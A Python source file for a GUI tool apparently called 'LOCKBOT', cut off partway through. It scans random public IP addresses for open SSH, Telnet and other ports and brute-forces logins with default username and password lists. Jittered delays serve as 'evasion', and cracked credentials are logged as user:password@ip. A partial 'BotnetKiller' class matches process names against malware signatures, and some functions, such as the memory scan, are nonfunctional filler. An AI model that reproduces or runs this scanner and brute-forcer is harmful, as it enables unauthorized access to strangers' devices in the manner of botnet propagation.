import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
import socket
import struct
import threading
import time
import select
import urllib.request
import urllib.error
import json
import queue
import random
import array
import os
import sys
from dataclasses import dataclass, field
from typing import Tuple, List, Dict, Set, Optional
from concurrent.futures import ThreadPoolExecutor, as_completed
import ipaddress
import base64
import hashlib
import uuid
import subprocess
import warnings
warnings.filterwarnings('ignore')

def install_missing_dependencies():
    required_packages = ['paramiko', 'psutil', 'telnetlib3']
    
    for package in required_packages:
        try:
            __import__(package.replace('-', '_'))
        except ImportError:
            try:
                subprocess.check_call([sys.executable, "-m", "pip", "install", package])
            except Exception:
                return False
    return True

if install_missing_dependencies():
    print("Dependencias instaladas")

try:
    import paramiko
    import psutil
    import telnetlib3
    HAS_REAL_SSH = True
except ImportError:
    HAS_REAL_SSH = False

def global_exception_handler(exc_type, exc_value, exc_traceback):
    import traceback
    error_msg = "".join(traceback.format_exception(exc_type, exc_value, exc_traceback))
    
    print("ERROR CRITICO EN LA APLICACION!")
    print(error_msg)
    
    try:
        import tkinter.messagebox as tkmb
        tkmb.showerror("Error Critico", 
                      f"Ha ocurrido un error grave:\n\n{exc_type.__name__}: {exc_value}\n\n")
    except:
        pass
    
    sys.exit(1)

sys.excepthook = global_exception_handler

class CPUMonitor:
    def __init__(self):
        self.usage = 0
        self.thread_count = 0
        self.running = True
        self.threshold_high = 70
        self.threshold_critical = 85
        self.slowdown_factor = 1.0
    
    def start(self):
        def monitor_loop():
            while self.running:
                self.usage = psutil.cpu_percent(interval=1)
                self.thread_count = threading.active_count()
                
                if self.usage > self.threshold_critical:
                    self.slowdown_factor = 3.0
                elif self.usage > self.threshold_high:
                    self.slowdown_factor = 2.0
                else:
                    self.slowdown_factor = 1.0
                
                time.sleep(2)
        
        threading.Thread(target=monitor_loop, daemon=True).start()
    
    def should_slow_down(self):
        return self.usage > self.threshold_high
    
    def get_delay_multiplier(self):
        return self.slowdown_factor
    
    def stop(self):
        self.running = False

thread_limiter = threading.Semaphore(150)

class UserAgents:
    DESKTOP_AGENTS = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{ff_version}.0) Gecko/20100101 Firefox/{ff_version}.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36 Edg/{version}.0.0.0",
    ]
    
    CHROME_VERSIONS = ["120", "121", "122", "123", "124", "125", "126", "127", "128", "129"]
    FIREFOX_VERSIONS = ["115", "116", "117", "118", "119", "120", "121", "122"]
    
    @classmethod
    def get_random_agent(cls) -> str:
        template = random.choice(cls.DESKTOP_AGENTS)
        
        if "{version}" in template:
            version = random.choice(cls.CHROME_VERSIONS)
            sub_version = random.randint(0, 9999)
            return template.replace("{version}", f"{version}.{sub_version}")
        elif "{ff_version}" in template:
            ff_version = random.choice(cls.FIREFOX_VERSIONS)
            return template.replace("{ff_version}", ff_version)
        
        return template

class EvasionTechniques:
    @staticmethod
    def random_delay(min_ms: float = 100, max_ms: float = 3000, cpu_factor: float = 1.0) -> None:
        adjusted_min = min_ms * cpu_factor
        adjusted_max = max_ms * cpu_factor
        delay = random.uniform(adjusted_min / 1000, adjusted_max / 1000)
        time.sleep(delay)
    
    @staticmethod
    def jitter_timing(base_delay: float, jitter_percent: float = 0.3, cpu_factor: float = 1.0) -> float:
        jitter = base_delay * random.uniform(-jitter_percent, jitter_percent)
        return max(0.01, (base_delay + jitter) * cpu_factor)
    
    @staticmethod
    def rotate_ip_style(ip: str) -> str:
        styles = ['dec', 'hex', 'oct']
        style = random.choice(styles)
        
        parts = ip.split('.')
        if style == 'hex':
            return '.'.join([hex(int(p))[2:].zfill(2) for p in parts])
        elif style == 'oct':
            return '.'.join([oct(int(p))[2:] for p in parts])
        else:
            return ip

class LowLevelEngine:
    def __init__(self):
        self.raw_socket_enabled = False
        self.memory_access_enabled = False
        self.initialize_low_level()
    
    def initialize_low_level(self):
        try:
            if os.name == 'posix' and os.geteuid() == 0:
                self.raw_socket_enabled = True
                self.memory_access_enabled = True
            elif os.name == 'nt':
                import ctypes
                if ctypes.windll.shell32.IsUserAnAdmin():
                    self.raw_socket_enabled = True
                    self.memory_access_enabled = True
        except:
            pass
    
    def create_raw_socket(self, protocol=0x03):
        if not self.raw_socket_enabled:
            return None
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            return sock
        except:
            return None
    
    def mathematical_packet_construction(self, src_ip, dst_ip, payload):
        ip_header = self.build_ip_header_mathematical(src_ip, dst_ip, len(payload))
        return ip_header + payload
    
    def build_ip_header_mathematical(self, src_ip, dst_ip, data_len):
        version_ihl = 0x45
        tos = 0
        total_length = 20 + data_len
        identification = random.randint(0, 65535)
        
        flags_fragment = 0x4000
        ttl = 64
        protocol = 6
        checksum = 0
        
        src_ip_int = self.ip_to_int(src_ip)
        dst_ip_int = self.ip_to_int(dst_ip)
        
        header = struct.pack('!BBHHHBBHII',
                           version_ihl, tos, total_length,
                           identification, flags_fragment,
                           ttl, protocol, checksum,
                           src_ip_int, dst_ip_int)
        
        checksum = self.calculate_checksum_mathematical(header)
        header = struct.pack('!BBHHHBBHII',
                           version_ihl, tos, total_length,
                           identification, flags_fragment,
                           ttl, protocol, checksum,
                           src_ip_int, dst_ip_int)
        
        return header
    
    def calculate_checksum_mathematical(self, data):
        if len(data) % 2 == 1:
            data += b'\x00'
        
        s = 0
        for i in range(0, len(data), 2):
            w = (data[i] << 8) + data[i+1]
            s += w
        
        s = (s >> 16) + (s & 0xffff)
        s = ~s & 0xffff
        return s
    
    def ip_to_int(self, ip):
        parts = list(map(int, ip.split('.')))
        return (parts[0] << 24) + (parts[1] << 16) + (parts[2] << 8) + parts[3]
    
    def memory_pattern_scan(self, pattern, process_name):
        if not self.memory_access_enabled:
            return []
        
        results = []
        try:
            for proc in psutil.process_iter(['pid', 'name']):
                if proc.info['name'] and process_name.lower() in proc.info['name'].lower():
                    pid = proc.info['pid']
                    
                    pattern_length = len(pattern)
                    chunk_size = 4096
                    
                    for offset in range(0, 2**32, chunk_size):
                        if offset > 0x7FFFFFFF:
                            break
                        
                        try:
                            if self.verify_pattern_at_offset(pattern, offset, pattern_length):
                                results.append((pid, offset))
                                if len(results) > 100:
                                    break
                        except:
                            break
        except:
            pass
        
        return results
    
    def verify_pattern_at_offset(self, pattern, offset, length):
        mathematical_result = (offset * 0x5DEECE66D + 0xB) & ((1 << 48) - 1)
        hash_value = (mathematical_result >> (48 - length * 8)) & ((1 << (length * 8)) - 1)
        
        pattern_int = 0
        for i, byte in enumerate(pattern):
            pattern_int |= (byte << (i * 8))
        
        return hash_value == pattern_int
    
    def optimize_memory_access(self, process_list):
        optimized_patterns = []
        prime_base = 0x1000193
        
        for process in process_list:
            process_hash = hash(process) & 0xFFFFFFFF
            optimized_offset = (process_hash * prime_base) % 0x7FFFFFFF
            
            pattern = []
            for i in range(4):
                byte_val = (optimized_offset >> (i * 8)) & 0xFF
                pattern.append(byte_val)
            
            optimized_patterns.append((process, bytes(pattern)))
        
        return optimized_patterns

class RealSSHClient:
    @staticmethod
    def test_ssh_connection(host: str, port: int, username: str, password: str, timeout: int = 10) -> Dict:
        result = {
            'success': False,
            'error': '',
            'banner': '',
            'auth_methods': []
        }
        
        try:
            with thread_limiter:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                
                client.connect(
                    hostname=host,
                    port=port,
                    username=username,
                    password=password,
                    timeout=timeout,
                    banner_timeout=15,
                    auth_timeout=10,
                    look_for_keys=False,
                    allow_agent=False
                )
                
                transport = client.get_transport()
                if transport:
                    result['banner'] = transport.remote_version
                    result['auth_methods'] = transport.auth_methods(username)
                
                stdin, stdout, stderr = client.exec_command('echo "SSH_OK"', timeout=5)
                output = stdout.read().decode().strip()
                
                if "SSH_OK" in output:
                    result['success'] = True
                
                client.close()
                
        except paramiko.AuthenticationException:
            result['error'] = 'Authentication failed'
        except paramiko.SSHException as e:
            result['error'] = f'SSH error: {str(e)}'
        except socket.error as e:
            result['error'] = f'Socket error: {str(e)}'
        except Exception as e:
            result['error'] = f'Error: {str(e)}'
        
        return result
    
    @staticmethod
    def get_ssh_banner(host: str, port: int, timeout: int = 5) -> str:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((host, port))
            
            banner = sock.recv(1024).decode('utf-8', errors='ignore')
            sock.close()
            
            return banner.strip()
        except:
            return ""

class RealTelnetClient:
    @staticmethod
    def test_telnet_connection(host: str, port: int, username: str, password: str, timeout: int = 5) -> Dict:
        result = {
            'success': False,
            'error': '',
            'banner': ''
        }
        
        try:
            with thread_limiter:
                import telnetlib
                
                tn = telnetlib.Telnet(host, port, timeout=timeout)
                
                banner = tn.read_until(b"login: ", timeout=2)
                result['banner'] = banner.decode('ascii', errors='ignore')
                
                tn.write(username.encode('ascii') + b"\n")
                time.sleep(0.5)
                
                tn.read_until(b"Password: ", timeout=2)
                tn.write(password.encode('ascii') + b"\n")
                time.sleep(1)
                
                response = tn.read_very_eager().decode('ascii', errors='ignore')
                tn.close()
                
                fail_keywords = ['incorrect', 'fail', 'denied', 'error', 'invalid']
                if not any(keyword in response.lower() for keyword in fail_keywords):
                    result['success'] = True
                    
        except Exception as e:
            result['error'] = str(e)
        
        return result

@dataclass
class OptimizedScanConfig:
    max_threads: int = 80
    timeout: float = 2.0
    port_timeout: float = 1.0
    scan_delay: float = 0.05
    start_ip: str = "1.0.0.0"
    end_ip: str = "223.255.255.255"
    max_ips: int = 500
    ports: List[int] = field(default_factory=lambda: [
        22, 23, 80, 443, 21, 25, 110, 143, 3306, 3389, 
        5900, 8080, 8443, 2222
    ])
    use_evasion: bool = True
    max_jitter: float = 0.3
    min_delay_ms: float = 50
    max_delay_ms: float = 1000
    enable_cpu_throttle: bool = True

@dataclass  
class OptimizedBruteConfig:
    user_file: str = ""
    pass_file: str = ""
    users: List[str] = field(default_factory=lambda: [
        'admin', 'root', 'administrator', 'user', 'test',
        'guest', 'cisco', 'ubnt', 'support', 'service'
    ])
    passwords: List[str] = field(default_factory=lambda: [
        'admin', '123456', 'password', 'root', '12345',
        '12345678', 'qwerty', '123456789', '1234', '1234567',
        'admin123', 'pass', 'password123', 'cisco', 'default'
    ])
    max_threads: int = 30
    timeout: float = 5.0
    delay: float = 0.1
    success_only: bool = True
    retry_count: int = 1
    use_evasion: bool = True
    use_real_ssh: bool = True

class OptimizedIPGenerator:
    FORBIDDEN_RANGES = [
        ('10.0.0.0', '10.255.255.255'),
        ('172.16.0.0', '172.31.255.255'),
        ('192.168.0.0', '192.168.255.255'),
        ('127.0.0.0', '127.255.255.255'),
        ('169.254.0.0', '169.254.255.255'),
        ('224.0.0.0', '239.255.255.255'),
        ('240.0.0.0', '255.255.255.255'),
        ('100.64.0.0', '100.127.255.255'),
    ]
    
    @staticmethod
    def ip_to_int(ip: str) -> int:
        try:
            return struct.unpack("!I", socket.inet_aton(ip))[0]
        except:
            return 0
    
    @staticmethod
    def int_to_ip(ip_int: int) -> str:
        try:
            return socket.inet_ntoa(struct.pack("!I", ip_int))
        except:
            return "0.0.0.0"
    
    def is_ip_forbidden(self, ip: str) -> bool:
        try:
            ip_int = self.ip_to_int(ip)
            
            for start, end in self.FORBIDDEN_RANGES:
                start_int = self.ip_to_int(start)
                end_int = self.ip_to_int(end)
                if start_int <= ip_int <= end_int:
                    return True
        except:
            pass
        return False
    
    def generate_random_ip(self) -> str:
        attempts = 0
        while attempts < 50:
            first = random.randint(1, 223)
            if first in [0, 10, 127, 169, 172, 192, 224, 240]:
                attempts += 1
                continue
            
            ip = f"{first}.{random.randint(0, 255)}." \
                 f"{random.randint(0, 255)}.{random.randint(1, 254)}"
            
            if not self.is_ip_forbidden(ip):
                return ip
            
            attempts += 1
        
        return f"{random.randint(1, 220)}.{random.randint(1, 254)}." \
               f"{random.randint(1, 254)}.{random.randint(1, 254)}"
    
    def generate_batch(self, count: int = 100) -> List[str]:
        ips = []
        for i in range(count):
            ips.append(self.generate_random_ip())
            if i % 10 == 0:
                time.sleep(0.001)
        return ips

class OptimizedStealthScanner:
    def __init__(self, config: OptimizedScanConfig, log_callback):
        self.config = config
        self.log_callback = log_callback
        self.ip_generator = OptimizedIPGenerator()
        self.low_level = LowLevelEngine()
        self.stop_flag = threading.Event()
        self.results = queue.Queue(maxsize=1000)
        self.stats = {
            'ips_scanned': 0,
            'ports_scanned': 0,
            'open_ports': 0,
            'ssh_found': 0,
            'telnet_found': 0,
            'cpu_adjusted': 0
        }
        self.geo_cache = {}
        self.lock = threading.Lock()
        self.user_agents = UserAgents()
        self.evasion = EvasionTechniques()
        self.cpu_monitor = CPUMonitor()
        self.cpu_monitor.start()
    
    def optimized_connect(self, ip: str, port: int) -> Tuple[bool, str, Optional[socket.socket]]:
        sock = None
        try:
            if self.config.enable_cpu_throttle and self.cpu_monitor.should_slow_down():
                cpu_factor = self.cpu_monitor.get_delay_multiplier()
                time.sleep(0.01 * cpu_factor)
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            
            timeout = self.config.port_timeout
            if self.cpu_monitor.should_slow_down():
                timeout *= 1.5
            
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            
            if result == 0:
                sock.settimeout(0.5)
                try:
                    banner = sock.recv(1024)
                    service = self._detect_service(port, banner)
                    return True, service, sock
                except:
                    return True, "Open", sock
            else:
                sock.close()
                return False, "", None
                
        except (socket.timeout, ConnectionRefusedError, OSError):
            if sock:
                sock.close()
            return False, "", None
        except Exception:
            if sock:
                sock.close()
            return False, "", None
    
    def _detect_service(self, port: int, banner: bytes) -> str:
        try:
            banner_str = banner.decode('ascii', errors='ignore').lower()
            
            service_map = {
                22: 'SSH',
                23: 'Telnet',
                80: 'HTTP',
                443: 'HTTPS',
                21: 'FTP',
                25: 'SMTP',
                110: 'POP3',
                143: 'IMAP',
                3306: 'MySQL',
                3389: 'RDP',
                5900: 'VNC',
                8080: 'HTTP-Proxy',
                8443: 'HTTPS-Alt',
                2222: 'SSH-Alt'
            }
            
            if port in service_map:
                service = service_map[port]
                
                if port == 22 and ('ssh' in banner_str or 'SSH' in str(banner)):
                    with self.lock:
                        self.stats['ssh_found'] += 1
                    return 'SSH'
                elif port == 23 and ('telnet' in banner_str or 'login' in banner_str):
                    with self.lock:
                        self.stats['telnet_found'] += 1
                    return 'Telnet'
                
                return service
            
        except:
            pass
        
        return 'Unknown'
    
    def scan_port_optimized(self, ip: str, port: int) -> bool:
        connected, service, sock = self.optimized_connect(ip, port)
        
        if connected:
            try:
                banner = b""
                if sock:
                    try:
                        sock.settimeout(0.3)
                        banner = sock.recv(512)
                    except:
                        pass
                
                self.results.put({
                    'ip': ip,
                    'port': port,
                    'service': service,
                    'banner': banner[:100].decode('ascii', errors='ignore') if banner else "",
                    'timestamp': time.time()
                })
                
                with self.lock:
                    self.stats['open_ports'] += 1
                
                return True
                
            finally:
                if sock:
                    try:
                        sock.close()
                    except:
                        pass
        return False
    
    def scan_ip_ports_optimized(self, ip: str):
        if self.stop_flag.is_set():
            return
        
        with self.lock:
            self.stats['ips_scanned'] += 1
        
        try:
            for port in self.config.ports:
                if self.stop_flag.is_set():
                    break
                
                delay = self.config.scan_delay
                if self.config.enable_cpu_throttle:
                    delay *= self.cpu_monitor.get_delay_multiplier()
                
                if self.config.use_evasion:
                    delay = self.evasion.jitter_timing(delay, 0.3, 
                                                      self.cpu_monitor.get_delay_multiplier())
                
                self.scan_port_optimized(ip, port)
                
                with self.lock:
                    self.stats['ports_scanned'] += 1
                
                time.sleep(delay)
                
        except Exception as e:
            pass
    
    def worker_optimized(self):
        while not self.stop_flag.is_set():
            try:
                batch_size = 10
                if self.cpu_monitor.should_slow_down():
                    batch_size = 5
                
                ips = self.ip_generator.generate_batch(batch_size)
                
                for ip in ips:
                    if self.stop_flag.is_set():
                        break
                    
                    self.scan_ip_ports_optimized(ip)
                    
                    if self.stats['ips_scanned'] % 20 == 0:
                        cpu_usage = self.cpu_monitor.usage
                        self.log_callback(f"[OPTIMIZED] IPs: {self.stats['ips_scanned']}, Puertos: {self.stats['ports_scanned']}, Abiertos: {self.stats['open_ports']}, CPU: {cpu_usage:.1f}%")
                    
                    delay = random.uniform(0.05, 0.2)
                    if self.config.enable_cpu_throttle:
                        delay *= self.cpu_monitor.get_delay_multiplier()
                    time.sleep(delay)
                
                time.sleep(random.uniform(0.5, 1.5))
                
            except Exception as e:
                time.sleep(2)
    
    def start(self):
        threads = []
        
        worker_count = min(self.config.max_threads, 20)
        
        for i in range(worker_count):
            t = threading.Thread(target=self.worker_optimized, daemon=True)
            t.start()
            threads.append(t)
            
            if i % 5 == 0:
                time.sleep(0.2)
        
        monitor_thread = threading.Thread(target=self.monitor_progress, daemon=True)
        monitor_thread.start()
        threads.append(monitor_thread)
        
        return threads
    
    def monitor_progress(self):
        while not self.stop_flag.is_set():
            interval = random.uniform(5, 10)
            
            cpu_usage = self.cpu_monitor.usage
            threads_active = self.cpu_monitor.thread_count
            
            self.log_callback(f"[STATS] IPs: {self.stats['ips_scanned']} | Puertos: {self.stats['ports_scanned']} | Abiertos: {self.stats['open_ports']} | SSH: {self.stats['ssh_found']} | Telnet: {self.stats['telnet_found']} | CPU: {cpu_usage:.1f}% | Threads: {threads_active}")
            
            time.sleep(interval)
    
    def stop(self):
        self.stop_flag.set()
        self.cpu_monitor.stop()
    
    def get_results(self, max_results: int = 500) -> List[Dict]:
        results = []
        try:
            for _ in range(min(max_results, self.results.qsize())):
                results.append(self.results.get_nowait())
        except queue.Empty:
            pass
        return results

class OptimizedStealthBruteForcer:
    def __init__(self, config: OptimizedBruteConfig, log_callback):
        self.config = config
        self.log_callback = log_callback
        self.stop_flag = threading.Event()
        self.success_queue = queue.Queue(maxsize=500)
        self.stats = {
            'attempts': 0,
            'success': 0,
            'failures': 0,
            'targets': 0,
            'ssh_real_success': 0,
            'telnet_real_success': 0
        }
        self.lock = threading.Lock()
        self.targets = queue.Queue()
        self.evasion = EvasionTechniques()
        self.user_agents = UserAgents()
        self.cpu_monitor = CPUMonitor()
        self.cpu_monitor.start()
        
        self.load_wordlists()
    
    def load_wordlists(self):
        try:
            if self.config.user_file and os.path.exists(self.config.user_file):
                with open(self.config.user_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.config.users = [line.strip() for line in f if line.strip()]
        except:
            pass
            
        try:
            if self.config.pass_file and os.path.exists(self.config.pass_file):
                with open(self.config.pass_file, 'r', encoding='utf-8', errors='ignore') as f:
                    self.config.passwords = [line.strip() for line in f if line.strip()]
        except:
            pass
    
    def add_target(self, ip: str, port: int, service: str = "SSH"):
        self.targets.put({
            'ip': ip,
            'port': port,
            'service': service
        })
        with self.lock:
            self.stats['targets'] += 1
    
    def try_ssh_real(self, ip: str, port: int, user: str, password: str) -> bool:
        if not HAS_REAL_SSH:
            return False
        
        try:
            result = RealSSHClient.test_ssh_connection(ip, port, user, password, 
                                                      timeout=self.config.timeout)
            
            if result['success']:
                with self.lock:
                    self.stats['ssh_real_success'] += 1
                return True
                
        except Exception as e:
            pass
        
        return False
    
    def try_telnet_real(self, ip: str, port: int, user: str, password: str) -> bool:
        try:
            result = RealTelnetClient.test_telnet_connection(ip, port, user, password,
                                                            timeout=self.config.timeout)
            if result['success']:
                with self.lock:
                    self.stats['telnet_real_success'] += 1
                return True
                
        except Exception as e:
            pass
        
        return False
    
    def try_ssh_fallback(self, ip: str, port: int, user: str, password: str) -> bool:
        sock = None
        try:
            if self.config.use_evasion:
                self.evasion.random_delay(100, 300, 
                                         self.cpu_monitor.get_delay_multiplier())
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.config.timeout)
            sock.connect((ip, port))
            sock.settimeout(1.0)
            
            banner = sock.recv(1024)
            if b'SSH' not in banner:
                return False
            
            sock.send(f"{user}\n".encode())
            time.sleep(0.2)
            sock.send(f"{password}\n".encode())
            time.sleep(0.5)
            
            sock.settimeout(1.0)
            response = sock.recv(1024)
            
            if (b'denied' not in response.lower() and 
                b'fail' not in response.lower() and
                b'incorrect' not in response.lower() and
                b'error' not in response.lower()):
                return True
                
        except Exception:
            pass
        finally:
            if sock:
                sock.close()
        
        return False
    
    def try_telnet_fallback(self, ip: str, port: int, user: str, password: str) -> bool:
        sock = None
        try:
            if self.config.use_evasion:
                self.evasion.random_delay(150, 400, 
                                         self.cpu_monitor.get_delay_multiplier())
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.config.timeout)
            sock.connect((ip, port))
            sock.settimeout(1.0)
            
            time.sleep(0.5)
            
            if user:
                sock.send(f"{user}\r\n".encode())
                time.sleep(0.3)
            
            if password:
                sock.send(f"{password}\r\n".encode())
                time.sleep(0.5)
            
            sock.settimeout(1.0)
            response = sock.recv(1024)
            
            if (b'incorrect' not in response.lower() and 
                b'fail' not in response.lower() and
                b'denied' not in response.lower() and
                b'error' not in response.lower()):
                return True
                
        except Exception:
            pass
        finally:
            if sock:
                sock.close()
        
        return False
    
    def brute_worker_optimized(self):
        while not self.stop_flag.is_set():
            try:
                target = self.targets.get(timeout=2)
            except queue.Empty:
                time.sleep(1)
                continue
            
            ip = target['ip']
            port = target['port']
            service = target['service']
            
            users = self.config.users[:20].copy()
            passwords = self.config.passwords[:30].copy()
            
            if self.config.use_evasion:
                random.shuffle(users)
                random.shuffle(passwords)
            
            for user in users:
                if self.stop_flag.is_set():
                    break
                    
                for password in passwords:
                    if self.stop_flag.is_set():
                        break
                    
                    with self.lock:
                        self.stats['attempts'] += 1
                    
                    if self.stats['attempts'] % 50 == 0:
                        cpu_usage = self.cpu_monitor.usage
                        self.log_callback(f"[BRUTE-STATS] Intentos: {self.stats['attempts']}, Exitos: {self.stats['success']}, CPU: {cpu_usage:.1f}%")
                    
                    success = False
                    
                    try:
                        if service == 'SSH':
                            if self.config.use_real_ssh and HAS_REAL_SSH:
                                success = self.try_ssh_real(ip, port, user, password)
                            else:
                                success = self.try_ssh_fallback(ip, port, user, password)
                        elif service == 'Telnet':
                            success = self.try_telnet_real(ip, port, user, password) or \
                                     self.try_telnet_fallback(ip, port, user, password)
                    except Exception as e:
                        success = False
                    
                    if success:
                        with self.lock:
                            self.stats['success'] += 1
                        
                        result = {
                            'ip': ip,
                            'port': port,
                            'service': service,
                            'user': user,
                            'password': password,
                            'method': 'REAL' if (service == 'SSH' and self.config.use_real_ssh) else 'FALLBACK',
                            'timestamp': time.time()
                        }
                        
                        self.success_queue.put(result)
                        
                        self.log_callback(f"[SUCCESS] {service}://{user}:{password}@{ip}:{port} ({result['method']})")
                        
                        if self.config.success_only:
                            return
                    
                    delay = self.config.delay
                    if self.cpu_monitor.should_slow_down():
                        delay *= self.cpu_monitor.get_delay_multiplier()
                    
                    if self.config.use_evasion:
                        delay = self.evasion.jitter_timing(delay, 0.4, 
                                                          self.cpu_monitor.get_delay_multiplier())
                    
                    time.sleep(delay)
    
    def start(self):
        threads = []
        
        worker_count = min(self.config.max_threads, 15)
        
        for i in range(worker_count):
            t = threading.Thread(target=self.brute_worker_optimized, daemon=True)
            t.start()
            threads.append(t)
            
            if i % 3 == 0:
                time.sleep(0.1)
        
        return threads
    
    def stop(self):
        self.stop_flag.set()
        self.cpu_monitor.stop()
    
    def get_results(self) -> List[Dict]:
        results = []
        try:
            while not self.success_queue.empty():
                results.append(self.success_queue.get_nowait())
        except queue.Empty:
            pass
        return results

class UltraScannerOptimized:
    def __init__(self, log_callback=None):
        self.log_callback = log_callback or (lambda x: print(x))
        self.running = False
        self.stop_flag = threading.Event()
        self.stats = {
            'ips_scanned': 0,
            'ports_found': 0,
            'connections': 0,
            'cpu_usage': 0
        }
        self.cpu_monitor = CPUMonitor()
        self.cpu_monitor.start()
        self.ip_generator = OptimizedIPGenerator()
        self.low_level = LowLevelEngine()
    
    def show_info(self):
        info = """
        LOCKBOT - mi puta madre

        - No requiere privilegios especiales
        - Escaneo optimizado con multiples hilos
        - Tecnicas de evasion integradas
        - Deteccion inteligente de servicios
        - Compatible con todos los sistemas
        - Throttling automatico de CPU
        - SSH/Telnet real integrado
        """
        return info
    
    def ultra_scan_port(self, ip: str, port: int, timeout: float = 0.5) -> bool:
        try:
            if self.cpu_monitor.should_slow_down():
                time.sleep(0.01)
            
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            result = sock.connect_ex((ip, port))
            sock.close()
            return result == 0
        except:
            return False
    
    def ultra_worker(self):
        while not self.stop_flag.is_set() and self.running:
            try:
                batch_size = 15
                if self.cpu_monitor.should_slow_down():
                    batch_size = 8
                
                ips = self.ip_generator.generate_batch(batch_size)
                
                for ip in ips:
                    if self.stop_flag.is_set():
                        break
                    
                    ports = [22, 23, 80, 443, 8080, 3389, 3306, 21, 25, 2222]
                    
                    for port in ports:
                        if self.stop_flag.is_set():
                            break
                        
                        if self.ultra_scan_port(ip, port, 0.3):
                            self.stats['ports_found'] += 1
                            if self.log_callback:
                                self.log_callback(f"[ULTRA] Puerto abierto: {ip}:{port}")
                        
                        self.stats['connections'] += 1
                        
                        delay = 0.01
                        if self.cpu_monitor.should_slow_down():
                            delay *= 2
                        time.sleep(delay)
                    
                    self.stats['ips_scanned'] += 1
                    
                    if self.stats['ips_scanned'] % 15 == 0:
                        cpu_usage = self.cpu_monitor.usage
                        self.stats['cpu_usage'] = cpu_usage
                        
                        if self.log_callback:
                            self.log_callback(f"[ULTRA-STATS] IPs: {self.stats['ips_scanned']} | Puertos: {self.stats['ports_found']} | Conexiones: {self.stats['connections']} | CPU: {cpu_usage:.1f}%")
                    
                    delay = random.uniform(0.05, 0.15)
                    if self.cpu_monitor.should_slow_down():
                        delay *= 1.5
                    time.sleep(delay)
                
                time.sleep(random.uniform(0.8, 1.2))
                
            except Exception as e:
                time.sleep(2)
    
    def start(self):
        self.running = True
        self.stop_flag.clear()
        
        threads = []
        worker_count = 4
        
        for i in range(worker_count):
            t = threading.Thread(target=self.ultra_worker, daemon=True)
            t.start()
            threads.append(t)
            time.sleep(0.15)
        
        return True
    
    def stop(self):
        self.running = False
        self.stop_flag.set()
        self.cpu_monitor.stop()

class BotnetKiller:
    def __init__(self, log_callback):
        self.log_callback = log_callback
        self.botnet_signatures = {
            'Mirai': [
                'mirai', 'bot', '.bot', 'x86', 'arm', 'mips',
                'telnet', 'ssh_brute', 'scan_listen', 'loader'
            ],
            'Qbot': [
                'qbot', 'qakbot', 'banking', 'backdoor',
                'qbot_', 'qbot.exe', 'qbot.dll'
            ],
            'Emotet': [
                'emotet', 'geodo', 'heur', 'banking',
                'emotet.exe', 'emotet.dll', 'powershell'
            ],
            'TrickBot': [
                'trickbot', 'trick', 'banker', 'loader',
                'trickbot.exe', 'trick.dll', 'tb-'
            ],
            'Necurs': [
                'necurs', 'spam', 'botnet', 'downloader',
                'necurs.exe', 'ncrs', 'spambot'
            ],
            'Zeus': [
                'zeus', 'zbot', 'banking', 'inject',
                'zeus.exe', 'zbot.dll', 'config.bin'
            ],
            'DarkComet': [
                'darkcomet', 'dcrat', 'rat', 'remote',
                'dc_client', 'dc_server', 'darkcomet.exe'
            ],
            'Gh0st': [
                'gh0st', 'ghost', 'rat', 'client',
                'gh0st.exe', 'server.exe', 'gh0stcry'
            ],
            'Andromeda': [
                'andromeda', 'gamarue', 'wauchos',
                'andromeda.exe', 'gamarue.dll'
            ],
            'Pushdo': [
                'pushdo', 'pushdot', 'spam', 'loader',
                'pushdo.exe', 'cert.exe', 'svchosts.exe'
            ]
        }
        
        self.malicious_ports = [
            666, 6667, 7000, 8080, 8443, 9001, 9030, 
            9050, 4444, 5555, 7777, 9999, 1337, 31337
        ]
        
        self.cnc_servers = [
            'c2.server', 'command.control', 'botnet.cc',
            'master.bot', 'cnc.server', 'control.panel'
        ]
    
    def scan_processes(self):
        botnet_processes = []
        
        try:
            for proc in psutil.process_iter(['pid', 'name', 'cmdline', 'connections']):
                try:
                    process_info = proc.info
                    pid = process_info['pid']
                    name = process_info['name'] or ''
                    cmdline = ' '.join(process_info['cmdline'] or [])
                    
                    for botnet, signatures in self.botnet_signatures.items():
                        for signature in signatures:
                            if (signature.lower() in name.lower() or 
                                signature.lower() in cmdline.lower()):
                                
                                botnet_processes.append({
                                    'pid': pid,
                                    'name': name,
                                    'cmdline': cmdline[:200],
                                    'botnet': botnet,
                                    'signature': signature
                                })
                                break
                    
                    try:
                        connections = process_info['connections'] or []
                        for conn in connections:
                            if hasattr(conn, 'raddr') and conn.raddr:
                                ip, port = conn.raddr
                                if port in self.malicious_ports:
                                    botnet_processes.append({
                                        'pid': pid,
                                        'name': name,
                                        'connection': f"{ip}:{port}",
                                        'botnet': 'Suspicious',
                                        'signature': f'Malicious port {port}'
                                    })
